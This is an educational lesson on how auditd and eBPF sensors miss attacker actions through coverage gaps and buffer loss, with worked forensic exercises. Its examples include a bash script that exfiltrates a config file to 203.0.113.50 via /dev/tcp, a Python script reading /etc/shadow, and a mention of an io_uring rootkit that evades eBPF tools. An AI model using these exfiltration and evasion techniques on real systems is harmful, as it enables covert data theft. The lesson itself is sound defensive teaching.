## eBPF Events and Sensor Blind Spots

### Advance Organizer

This is the "what was never written down?" unit of host evidence. You have read `auditd` records. Now you add a second kind of sensor and learn to predict what each one misses. To rebuild an attack timeline, you must know whether a missing record means "it did not happen" or "nobody was looking."

**Refreshers**

- **ch01.it01:** a shell usually runs an external command by creating a child (`fork`/`clone`), and the child calls `execve` to replace its program and pass the argument list.
- **ch01.it04:** `comm` and `argv` are self-reported, so the executable path and file hash are stronger evidence of what ran.

**Words you need first**

| Term | Plain meaning |
| --- | --- |
| Kernel | The core of the operating system. Programs ask it to do things through system calls. |
| Sensor | Anything that turns activity into records. |
| Agent | The sensor's ordinary program, which collects records outside the kernel. |
| Shell builtin | A command the shell carries out itself, inside its own process, without `execve`. |

**Three new ideas**

- An **eBPF kernel hook** is a named point inside the kernel where a small, safety-checked program (an eBPF program) can be attached. It runs each time the kernel passes that point.
- A **sensor coverage gap** is an action the sensor is not set up to record.
- **Event loss under load** is an action the sensor should record, but drops because events arrive faster than it can handle them.

> [!question] Entry Prediction  
> A web application on host `10.20.4.17` runs as user ID 33. It started at boot, so nobody logged in and its audit login ID is unset (`auid=4294967295`). An attacker makes it run `/bin/bash /tmp/.c/s.sh`:
>
> 
>
```bash
#!/bin/bash
id                                               # line 2: external program
read -r line < /srv/app/db.conf                  # line 3: builtin reads a file
printf '%s' "$line" > /dev/tcp/203.0.113.50/443  # line 4: builtin sends it out
```
>
> `/dev/tcp/...` is not a real file. Bash treats that path as "open a TCP connection to this address and port."
>
> **Sensor A, `auditd` rules** (`-F` adds a filter, and `b64` means 64-bit system calls):
>
> 
>
```text
-a always,exit -F arch=b64 -S execve -k exec
-a always,exit -F arch=b64 -S connect -F auid>=1000 -F auid!=unset -k net
```
>
> **Sensor B:** an eBPF program on the hook `sched_process_exec`, which fires after a program is successfully replaced.
>
> Assume a quiet host. For the launch and lines 2, 3 and 4, which does each sensor record?

> [!check]- Answer & Why
>
| Action | `auditd` | eBPF exec | Why |
| --- | --- | --- | --- |
| Launch bash | Yes | Yes | It is an `execve`. |
| Line 2, `id` | Yes | Yes | It is an `execve` in a child. |
| Line 3, read file | No | No | No program is replaced, and no rule selects file opening. |
| Line 4, send data | **No** | **No** | No program is replaced. The `connect` rule rejects an unset `auid`. |
>
> The two most damaging actions leave no record from either sensor.

### Intuition to Formalism (Concreteness Fading)

#### Concrete: the raw records

All records are from 3 November 2026, UTC. The `auditd` records are trimmed.

```text
type=SYSCALL msg=audit(1793690102.114:8812): arch=c000003e syscall=59 success=yes ppid=2140 pid=3310 auid=4294967295 uid=33 euid=33 comm="bash" exe="/usr/bin/bash" key="exec"
type=EXECVE  msg=audit(1793690102.114:8812): argc=2 a0="/bin/bash" a1="/tmp/.c/s.sh"
type=SYSCALL msg=audit(1793690102.131:8813): arch=c000003e syscall=59 success=yes ppid=3310 pid=3311 auid=4294967295 uid=33 euid=33 comm="id" exe="/usr/bin/id" key="exec"
type=EXECVE  msg=audit(1793690102.131:8813): argc=1 a0="id"
```

The eBPF agent's output (an illustrative format, since fields vary by product):

```json
{"ts":"2026-11-03T07:15:02.114Z","event":"exec","pid":3310,"ppid":2140,"uid":33,"exe":"/usr/bin/bash","argv":["/bin/bash","/tmp/.c/s.sh"]}
{"ts":"2026-11-03T07:15:02.131Z","event":"exec","pid":3311,"ppid":3310,"uid":33,"exe":"/usr/bin/id","argv":["id"]}
```

A third witness sits off the host. A network gateway logs **flow metadata**: who connected to whom, when, and how many bytes, without the contents.

```json
{"ts":"2026-11-03T07:15:02.160Z","src":"10.20.4.17","dst":"203.0.113.50","dport":443,"bytes_out":212}
```

#### Representational: line up the witnesses

| What happened | `auditd` | eBPF exec | Gateway |
| --- | --- | --- | --- |
| bash starts the script | serial 8812 | PID 3310 | nothing |
| `id` runs | serial 8813 | PID 3311 | nothing |
| `db.conf` is read | **silent** | **silent** | nothing |
| 212 bytes leave | **silent** | **silent** | flow record |

The flow record matches the host by source IP and falls 46 ms after bash started. It carries no process ID. Saying "PID 3310 sent those bytes" is an inference from address and timing, and no record states it.

The records also show only the script's **path**. They do not show what was inside it. A recorded action can still be missing the detail you need.

#### Abstract: the three gates

```mermaid
flowchart TD
    A["Attacker action"] --> H{"Gate 1: is a hook or rule<br/>on the path it takes?"}
    H -- "no" --> G["Coverage gap<br/>missing every time"]
    H -- "yes" --> F{"Gate 2: does it pass<br/>every filter?"}
    F -- "no" --> G
    F -- "yes" --> B{"Gate 3: does the buffer<br/>have room right now?"}
    B -- "no" --> L["Event loss<br/>missing depending on load"]
    B -- "yes" --> R["Record reaches auditd<br/>or the agent"]
```

Score each gate 1 (open) or 0 (closed):

$$
\text{Recorded} = \text{Hook} \times \text{Filter} \times \text{Buffer}
$$

One zero anywhere means no record. A zero at Hook or Filter is a **coverage gap**. A zero at Buffer is **event loss**.

#### Worked example: line 4 through the gates

1. **Name the system calls.** Bash itself creates a connection and writes to it. *Why first:* sensors react to kernel activity, not to lines of script.
2. **eBPF exec, Hook = 0.** No `execve` occurs, so the exec hook is never passed. *Why this settles it:* a zero makes the whole product zero.
3. **`auditd`, Hook = 1.** A rule selects `connect`.
4. **`auditd`, Filter = 0.** `auid` is unset, so `auid!=unset` fails. *Why it matters:* services started at boot have no login, so this filter hides exactly the processes exposed to web attackers.
5. **Repair the gap.** Add a rule keyed on the service's user ID, which the process does have:

```text
-a always,exit -F arch=b64 -S connect -F uid=33 -k net_app
```

A repeat of line 4 would now produce a `SYSCALL` record plus a record holding the destination as a hex-encoded field, `saddr=020001BBCB0071320000000000000000`. Here `01BB` is port 443 and `CB007132` is `203.0.113.50`. You still would not see the bytes sent. A busy web application may make many connections, so measure the added volume.

> [!question] Faded example: close the gap on line 3  
> You add `-a always,exit -F arch=b64 -S openat -F uid=33 -k app_open`. (`openat` is the system call that opens a file here.) Fill in Hook, Filter and Buffer for `auditd` on a quiet host. Then decide: does eBPF exec change, and does the new record contain the password inside `db.conf`?

> [!check]- Answer & Why  
> Hook = 1 (the rule selects `openat`), Filter = 1 (the process has `uid=33`), Buffer = 1 (quiet host), so it is recorded.
>
> eBPF exec stays at Hook = 0, because changing `auditd` rules does nothing to another sensor.
>
> The record shows that the path was opened, not the bytes read. "Opened `db.conf`" is supported. "Stole this password" needs more evidence.

### First-Principles Mechanism & Misconceptions

#### How an eBPF sensor works

1. The agent loads a small program into the kernel.
2. The kernel checks that the program is safe to run, then attaches it to the hook.
3. Each time execution passes the hook, the program copies facts such as PID and user ID into a **ring buffer**, a fixed-size queue.
4. The agent reads from the other end of the queue.

The attacker's program cannot opt out of a hook that sits on the path it takes. That is the real strength. The choice of hook also sets the limits:

| Hook | Records | Misses |
| --- | --- | --- |
| `sys_enter_execve` | Every `execve` attempt, including failed ones | Programs started with the sibling call `execveat` |
| `sched_process_exec` | Successful program replacement by either call | Failed attempts |

#### Paths that go around system call hooks

Linux has a feature called `io_uring`, where a program places work requests in a shared queue and the kernel carries them out without a separate system call for each one. In 2025, the security company ARMO released a proof-of-concept named Curing, and reported that Falco and Tetragon were blind to io_uring-based operations, both being eBPF-capable security tools. The Tetragon team's position was that it can hook almost anywhere, so coverage depends on configuration. Check your sensor's current documentation, since products change. [thehackernews](https://thehackernews.com/2025/04/linux-iouring-poc-rootkit-bypasses.html?hl=ko_KR&m=1)[Bleeping Computer](https://bleepingcomputer.com/news/security/linux-io-uring-security-blindspot-allows-stealthy-rootkit-attacks)

#### Why events get lost

The kernel does not wait for a slow agent. In an eBPF ring buffer, when no space is left, the reservation fails without blocking. The attacker's program carries on, and that event is gone. [android-kvm.googlesource.com](https://android-kvm.googlesource.com/linux/+/refs/heads/debug/Documentation/bpf/ringbuf.rst)

**Worked arithmetic.** The buffer holds $C = 8{,}000$ events (real buffers are sized in bytes). Events arrive at 5,000 per second, the agent reads 3,000 per second, and the burst lasts 10 seconds. The buffer starts empty and both rates are steady.

1. The queue grows by $5{,}000 - 3{,}000 = 2{,}000$ events per second. *Why:* only the surplus piles up.
2. It is full after $8{,}000 / 2{,}000 = 4$ seconds. *Why:* capacity divided by growth rate.
3. For the remaining 6 seconds, the surplus is dropped: $6 \times 2{,}000 = 12{,}000$ events.
4. Of 50,000 produced, $12{,}000 / 50{,}000 = 24\%$ are lost.

| Second | Events in buffer | Total lost |
| --- | --- | --- |
| 0 | 0 | 0 |
| 2 | 4,000 | 0 |
| 4 | 8,000 | 0 |
| 6 | 8,000 | 4,000 |
| 10 | 8,000 | 12,000 |

To lose nothing in this burst, you need $C \ge 2{,}000 \times 10 = 20{,}000$. A bigger buffer only buys time. If arrivals stay above the read rate long enough, any buffer fills.

> [!question] Faded example: size the loss  
> Capacity is 10,000 events. Arrivals are 6,000 per second, reads are 4,000 per second, and the burst lasts 8 seconds. Find the fill time, the events lost, the fraction lost, and the smallest capacity that loses nothing.

> [!check]- Answer & Why  
> The surplus is 2,000 per second. Fill time is $10{,}000 / 2{,}000 = 5$ s. The remaining 3 s lose 6,000 events. That is $6{,}000 / 48{,}000 = 12.5\%$. Zero loss needs $2{,}000 \times 8 = 16{,}000$ slots, enough to hold the whole surplus.

#### Misconception: "A kernel-level sensor sees everything and never drops events"

> [!question] Predict  
> An attacker starts `/bin/true` thousands of times per second. During that flood, they run `/usr/bin/tar` once to pack up data. Your eBPF exec sensor runs inside the kernel. Is the `tar` record guaranteed?

> [!check]- Answer & Why: Refute, then repair  
> **No.** The `tar` event competes for the same buffer as the noise. If it arrives when the buffer is full, it is dropped.
>
> **Repair:** being in the kernel makes a sensor hard to sidestep *on the paths it hooks*. It promises nothing about unhooked paths, filtered events or a full buffer.

So check the loss counters before trusting silence:

- For `auditd`, `auditctl -s` shows `lost`, which counts records discarded because the kernel audit queue overflowed. [manpages.ubuntu.com](https://manpages.ubuntu.com/manpages/lunar/man8/auditctl.8.html)
- Falco, for example, counts the times the kernel tried to write to the shared buffer and found it full. [falco](https://falco.org/docs/event-sources/kernel/dropped-events)
- A custom eBPF ring buffer program should count its own failed reservations.

**More rules can mean less evidence.** Suppose a host produces 1,000 events per second and you add an unfiltered `openat` rule that adds 20,000 (illustrative figures). With reads at 3,000 per second, an 8,000-slot queue grows by 18,000 per second and fills in under half a second. You widened coverage and caused loss, including loss of the `execve` events you already had. Filter new rules and watch the counter.

### Contrasting Cases

| Case | `auditd` (original rules) | eBPF `sched_process_exec` | Diagnosis |
| --- | --- | --- | --- |
| **A.** Line 4 typed by an administrator who logged in (`auid=1001`) | Records `connect` | Silent | Same action, different login, different `auditd` coverage |
| **B.** The web app runs `/usr/bin/curl https://203.0.113.50/` | Records the exec, not the connection | Records the exec | The arguments reveal the intended destination, but neither records the connection |
| **C.** A program is started with `execveat` | Silent (rule lists only `execve`) | Records it | Gap from the choice of system call |
| **D.** A 32-bit program calls `execve` | Silent (rules list only `b64`) | Records it | Gap from the architecture filter |
| **Non-example:** `id` runs during a flood, no record appears, `lost` rises | Should have matched | Should have matched | **Loss**, not a coverage gap |

To tell them apart, repeat the action on a quiet test host with the same configuration. A coverage gap stays missing. An action that was lost to load normally appears.

### Exit Check (Unassisted Production)

> [!question] 1. Mechanism recall  
> Without looking back, name the three gates. Which failures are coverage gaps, and which are event loss? Why does the difference matter in an investigation?

> [!check]- Answer & Why  
> Hook, Filter, Buffer. A closed Hook or Filter is a coverage gap. A full Buffer is loss. A gap is predictable from configuration and tells you to seek another witness. Loss depends on conditions at that moment, so you check counters and treat the affected window as incomplete.

> [!question] 2. Discrimination  
> Both hosts run only an eBPF exec sensor.
>
> - **Host P:** drop counter is 0. Another source shows a shell read a key file using `read`.
> - **Host Q:** drop counter rose by 9,412. Another source shows `/usr/bin/scp` ran.
>
> Neither action has a sensor record. Explain each.

> [!check]- Answer & Why  
> **P is a coverage gap.** `read` is a builtin, so no `execve` passed the hook. A zero drop counter does not help, because no event was ever created.
>
> **Q is probably loss.** `scp` is a program launch the sensor should record, and drops occurred. It is not proof, because the counter does not say *which* events were dropped. Also confirm that the sensor was running and no filter excluded `scp`.

> [!question] 3. Novel transfer  
> Ana logs in (`auid=1002`) and runs `sudo python3 /home/ana/t.py`, so the script runs as root:
>
> 
>
```python
import os, socket
open("/etc/shadow").read()                           # line 2
s = socket.create_connection(("198.51.100.9", 443))  # line 3
os.system("/usr/bin/tar -czf /tmp/h.tgz /home")      # line 4: runs through /bin/sh
```
>
> `auditd` records `execve` and `execveat` for everyone, and `connect` only when `auid>=1000` and is set. The eBPF sensor hooks `sched_process_exec`. The host is quiet. Predict the records for the launch and lines 2 to 4. Then say what changes if a boot-time service runs the same script as root.

> [!check]- Answer & Why
>
| Action | `auditd` | eBPF exec | Why |
| --- | --- | --- | --- |
| Launch | `sudo` and `python3` | `sudo` and `python3` | Both are program launches. |
| Line 2 | Silent | Silent | No rule or hook covers file opening. |
| Line 3 | Records `connect` | Silent | `auid` stays 1002 even though the user ID is now 0. |
| Line 4 | `sh` and `tar` | `sh` and `tar` | `os.system` starts a shell, which starts `tar`. |
>
> Run by a boot-time service, the `auid` is unset, so line 3 disappears from `auditd`. Being root does not satisfy an `auid` filter.

> [!question] 4. Spiral link: witness statements and partial events  
> Serial 9001 has a `SYSCALL` record showing a successful `execve` of `/usr/bin/bash` by PID 5120, but no `EXECVE` record. The `lost` counter climbed that minute. A teammate writes: "Bash ran with no arguments." Rewrite the claim.

> [!check]- Answer & Why  
> "PID 5120 successfully executed `/usr/bin/bash`. Its arguments are not available. The argument record may have been discarded, since audit records were being lost at that time."
>
> A log line is a witness statement (ch00.it01), and one serial can gather several records (ch01.it02). A missing record is missing testimony. It is not testimony that the value was empty.

### Retention Anchors

**Primitives**

- **eBPF kernel hook:** a small checked program runs when the kernel passes a chosen point.
- **Coverage gap:** no hook or rule on the path, or a filter rejects the event.
- **Event loss:** the event qualified, but the buffer had no room.

**Causal edges**

- Shell builtin → no `execve` → an exec sensor is silent.
- Service started at boot → unset `auid` → an `auid` filter hides it.
- Arrival rate above read rate for long enough → full buffer → dropped events.
- More unfiltered rules → more arrivals → possible loss of evidence you already had.
- Host sensors silent + off-host flow record → the action is visible from another vantage point, with the process link inferred.

**Refuted misconception**

- "A kernel sensor sees everything and never drops." It sees what its hooks and filters select, and delivers what its buffer can hold.

**One sentence to keep:** "No record" means "not seen" until you have shown that the sensor would have seen it.
